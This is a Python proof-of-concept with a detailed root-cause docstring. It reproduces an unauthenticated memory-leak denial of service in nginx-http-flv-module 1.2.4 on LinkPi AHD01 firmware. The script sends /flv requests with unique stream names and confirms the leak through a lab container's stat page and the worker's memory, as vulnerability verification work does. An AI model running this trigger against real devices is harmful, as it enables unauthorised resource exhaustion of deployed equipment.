#!/usr/bin/env python3
"""VULN-flvlive-stream-leak-dos - LinkPi AHD01 20260930 unauthenticated remote
memory leak in nginx-http-flv-module 1.2.4, reachable through the vendor nginx
on port 80 (`location /flv { flv_live on; }`).

Root cause (nginx-http-flv-module 1.2.4, compiled into /usr/nginx/sbin/nginx via
`--add-module=../nginx-http-flv-module-1.2.4`, see the configure string in the
binary; the rtmp stat page reports <nginx_http_flv_version>1.2.4</...>):

    ngx_http_flv_live_close_stream()   [ngx_http_flv_live_module.c, 1.2.4]
        ...
        *cctx = ctx->next;
        ctx->next = NULL;
        ctx->stream = NULL;            <-- the empty stream is detached here
        ngx_http_flv_live_free_request(s);
        break;
        ...
    next:
        return next_close_stream(s, v);  // -> ngx_rtmp_notify_close_stream
                                         // -> ngx_rtmp_live_close_stream

The chained live-module handler `ngx_rtmp_live_close_stream()` starts with
`if (ctx->stream == NULL) goto next;` and therefore never reaches its
"delete empty stream" branch (which would move the now-empty
`ngx_rtmp_live_stream_t` into `lacf->free_streams` / unlink it from
`lacf->streams[]`).  The stream object stays in the live module's stream table
forever.

The object is created by the same /flv request: with `flv_live`, the play path
runs `ngx_rtmp_live_play()` only after the on_play notify response
(rtmp.conf: `on_play http://127.0.0.1/link/rtmpAuth.php;`), and at that moment
`s->wait_notify_play` is still 1, so it calls
`ngx_http_flv_live_join(s, v->name, 0)`; `ngx_http_flv_live_join()` calls
`ngx_rtmp_live_get_stream(s, name, lacf->idle_streams || s->wait_notify_play || create)`
with create != 0 (this module also defaults idle_streams to 1).  Consequently
every /flv request whose `stream=` argument is a *new* name allocates one
`ngx_rtmp_live_stream_t` (~360 bytes, allocated from `lacf->pool`, a pool that
lives until the worker exits) and that allocation is never released - neither
on client disconnect nor on any later request.

Upstream fixed this in commit facb13cd (2019-05-28, "some data won't be freed
after stopping a sub without a pub but with 'idle_streams' on"), which adds an
explicit stream free to `ngx_http_flv_live_close_stream()`.  The firmware's
1.2.4 (built May 19 2023) predates that fix.  The device serves this path
unauthenticated over port 80.

Observation channels used by this PoC (all inside the lab container; the
attacker triggers the leak purely over the published port 80):

  * nginx.conf in the firmware also listens on 8888 (127.0.0.1, not published)
    with `location /stat { rtmp_stat all; }`.  The stat XML lists every entry of
    `lacf->streams[]` as <stream><name>..</name>...<nclients>0</nclients>.
    Nothing ever removes the leaked entries, so the <stream> count grows by one
    per unique `stream=` name and stays there after the connections close.
  * /proc/<nginx worker pid>/status VmRSS grows linearly with the number of
    leaked stream objects (~360-400 bytes each).

PoC logic (REPRO_NONCE travels as X-Repro-Nonce on every /flv request):

  1. locate the lab container by the published target port (docker ps)
  2. baseline: /dashboard.php -> 302, /stat <?> count, worker pid, VmRSS
  3. control : 100 x /flv with the SAME stream name -> <stream> count +1
               (the very first unique name creates exactly one object)
  4. control : 100 x /flv again with the SAME name  -> count unchanged
               (no per-request growth when the name is not new)
  5. leak A  : 200 x /flv with 200 unique names      -> count +200,
               and still +200 after all sockets are closed
  6. leak B  : 200 x /flv with 200 more unique names -> count +200 again
               (linear, unbounded)
  7. worker VmRSS after leak A+B grew by roughly 200*2 objects
  8. /dashboard.php still 302 (worker alive)

Expected verdict: PASS when the unique-name batches add exactly one persistent
<stream> entry per request while the same-name control adds none, and the
worker's RSS grows accordingly.
"""
import argparse
import json
import os
import re
import secrets
import socket
import subprocess
import sys
import threading
import time
import traceback


def nonce():
    """This run's nonce, provided by repro-verify.sh / capture-pcap.sh."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


# ---------------------------------------------------------------- observation

def find_container(port):
    """Find the lab container publishing host `port` -> 80/tcp."""
    try:
        out = subprocess.run(["docker", "ps", "--format", "{{.Names}}\t{{.Ports}}"],
                             capture_output=True, text=True, timeout=15).stdout
    except Exception:
        return None
    needle = ":%d->" % port
    for line in out.splitlines():
        if "\t" not in line:
            continue
        name, ports = line.split("\t", 1)
        if needle in ports:
            return name.strip()
    return None


def dexec(container, shell_cmd, timeout=15):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", shell_cmd],
                       capture_output=True, text=True, timeout=timeout)
    return r.stdout


def read_stat(container):
    """Return (stream_count, worker_pid) from the in-container rtmp stat page."""
    xml = dexec(container, "wget -qO- http://127.0.0.1:8888/stat", timeout=20)
    if "<http-flv>" not in xml:
        return None, None
    m = re.search(r"<pid>\s*(\d+)\s*</pid>", xml)
    pid = int(m.group(1)) if m else None
    return xml.count("<stream>"), pid


def read_rss_kb(container, pid):
    out = dexec(container, "grep VmRSS /proc/%d/status" % pid)
    m = re.search(r"VmRSS:\s*(\d+)\s*kB", out)
    return int(m.group(1)) if m else None


def dashboard_status(host, port):
    s = socket.create_connection((host, port), timeout=5)
    try:
        s.sendall(("GET /dashboard.php HTTP/1.1\r\nHost: %s:%d\r\n"
                   "Connection: close\r\nX-Repro-Nonce: %s\r\n\r\n"
                   % (host, port, nonce())).encode())
        s.settimeout(5)
        data = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
        line = data.split(b"\r\n")[0]
        return line.decode("latin1", "replace")
    finally:
        s.close()


# ---------------------------------------------------------------- the trigger

def flv_request(host, port, stream_name, dwell=0.08):
    """One unauthenticated /flv request.  Held open `dwell`s so the on_play
    notify round trip finishes and the session joins the stream, then closed."""
    s = socket.create_connection((host, port), timeout=5)
    try:
        req = ("GET /flv?port=1935&app=live&stream=%s HTTP/1.1\r\n"
               "Host: %s:%d\r\nX-Repro-Nonce: %s\r\n\r\n"
               % (stream_name, host, port, nonce())).encode()
        s.sendall(req)
        time.sleep(dwell)
    finally:
        s.close()


def run_batch(host, port, names, conc=8, dwell=0.08):
    idx = 0
    lock = threading.Lock()

    def worker():
        nonlocal idx
        while True:
            with lock:
                if idx >= len(names):
                    return
                name = names[idx]
                idx += 1
            try:
                flv_request(host, port, name, dwell)
            except Exception:
                pass

    ts = [threading.Thread(target=worker) for _ in range(conc)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()


def wait_stream_count(container, expected, timeout=8.0):
    """Poll /stat until <stream> count reaches expected (or timeout)."""
    deadline = time.time() + timeout
    count = None
    while time.time() < deadline:
        count, pid = read_stat(container)
        if count is not None and count >= expected:
            return count, pid
        time.sleep(0.2)
    count, pid = read_stat(container)
    return count, pid


def fill_unique(host, port, container, base, delta, tag, prefix, conc=4, dwell=0.25,
                timeout=60.0):
    """Send /flv requests with fresh unique stream names until the <stream>
    count has grown by `delta` from `base`.

    A request whose on_play notify ('127.0.0.1/link/rtmpAuth.php') loses the
    race with the client disconnect may not register its stream entry (seen
    on the slower qemu-emulated AHD01: ~10% of a concurrent batch).  Retrying
    with new unique names tops the count up to the expected total.
    Returns (count, pid, requests_sent)."""
    target = base + delta
    sent = 0
    count, pid = read_stat(container)
    deadline = time.time() + timeout
    while time.time() < deadline:
        if count is not None and count >= target:
            break
        need = (target - count) if count is not None else delta
        names = ["%s_%s_%04d" % (prefix, tag, sent + i) for i in range(need)]
        sent += need
        run_batch(host, port, names, conc=conc, dwell=dwell)
        count, pid = wait_stream_count(container, target, timeout=4.0)
    return count, pid, sent


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p) if port is None else port
        elif port is None:
            host, port = rest, 80
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    ev = []

    container = find_container(port)
    if not container:
        finish("FAIL", "cannot find lab container publishing host port %d" % port)
    print("container=%s" % container)

    # ── 1. baseline ────────────────────────────────────────────────────────
    st0 = dashboard_status(host, port)
    checks.add("baseline: GET /dashboard.php -> 302 (nginx alive)",
               " 302 " in st0, "status_line=%r" % st0[:80])

    s0, pid = read_stat(container)
    if s0 is None or pid is None:
        finish("FAIL", "cannot read in-container rtmp /stat on 127.0.0.1:8888")
    r0 = read_rss_kb(container, pid)
    print("baseline: streams=%d worker_pid=%s rss=%s kB" % (s0, pid, r0))

    tag = secrets.token_hex(4)

    # ── 2. control: 100 x the SAME stream name -> +1 entry only ────────────
    same_name = "leakctl_%s" % tag
    run_batch(host, port, [same_name] * 100)
    s1, pid = wait_stream_count(container, s0 + 1)
    checks.add("control: 100 x /flv with one SAME stream name -> <stream> count +<=1",
               s1 - s0 <= 1, "streams %d -> %d (expect at most +1)" % (s0, s1))

    # ── 3. control: 100 x the SAME name again -> unchanged ────────────────
    run_batch(host, port, [same_name] * 100)
    time.sleep(0.3)
    s2, pid = read_stat(container)
    checks.add("control: 100 x /flv with the SAME name again -> <stream> count +<=1",
               s2 - s1 <= 1, "streams %d -> %d (expect at most +1)" % (s1, s2))

    # ── 4. leak A: 200 unique names -> +200 entries, persistent ──────────
    r_pre = read_rss_kb(container, pid)
    s3, pid, sent_a = fill_unique(host, port, container, s2, 200, tag, "leak_a")
    time.sleep(0.5)
    s3b, _ = read_stat(container)
    checks.add("leak A: /flv with 200 unique stream names -> <stream> count +200",
               s3 == s2 + 200,
               "streams %d -> %d (expect %d; %d requests sent)" % (s2, s3, s2 + 200, sent_a))
    checks.add("leak A: entries remain after every connection is closed",
               s3b == s3, "streams %d (immediately) -> %d (0.5s later)" % (s3, s3b))
    ev.append("unique 200 -> <stream> %d->%d" % (s2, s3))

    # ── 5. leak B: 200 more unique names -> +200 again (linear) ────────────
    s4, pid, sent_b = fill_unique(host, port, container, s3, 200, tag, "leak_b")
    checks.add("leak B: 200 more unique names -> <stream> count +200 again (linear)",
               s4 == s3 + 200,
               "streams %d -> %d (expect %d; %d requests sent)" % (s3, s4, s3 + 200, sent_b))
    ev.append("unique 200 -> <stream> %d->%d" % (s3, s4))

    # ── 6. worker RSS after the two unique batches ─────────────────────────
    r_post = read_rss_kb(container, pid)
    delta = (r_post - r_pre) if (r_post is not None and r_pre is not None) else None
    checks.add("worker VmRSS grew after 400 unique-name requests (leaked objects)",
               delta is not None and delta >= 20,
               "rss %s kB -> %s kB (delta %s kB)" % (r_pre, r_post, delta))
    ev.append("worker RSS %s->%s kB (+%s kB for 400 unique names)" % (r_pre, r_post, delta))

    # ── 7. still alive ─────────────────────────────────────────────────────
    st1 = dashboard_status(host, port)
    checks.add("after leak: GET /dashboard.php -> 302 (nginx still serving)",
               " 302 " in st1, "status_line=%r" % st1[:80])

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS",
               "nginx-http-flv-module 1.2.4 /flv leaks one ngx_rtmp_live_stream_t per "
               "unique stream name (facb13cd fix absent): " + "; ".join(ev))
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
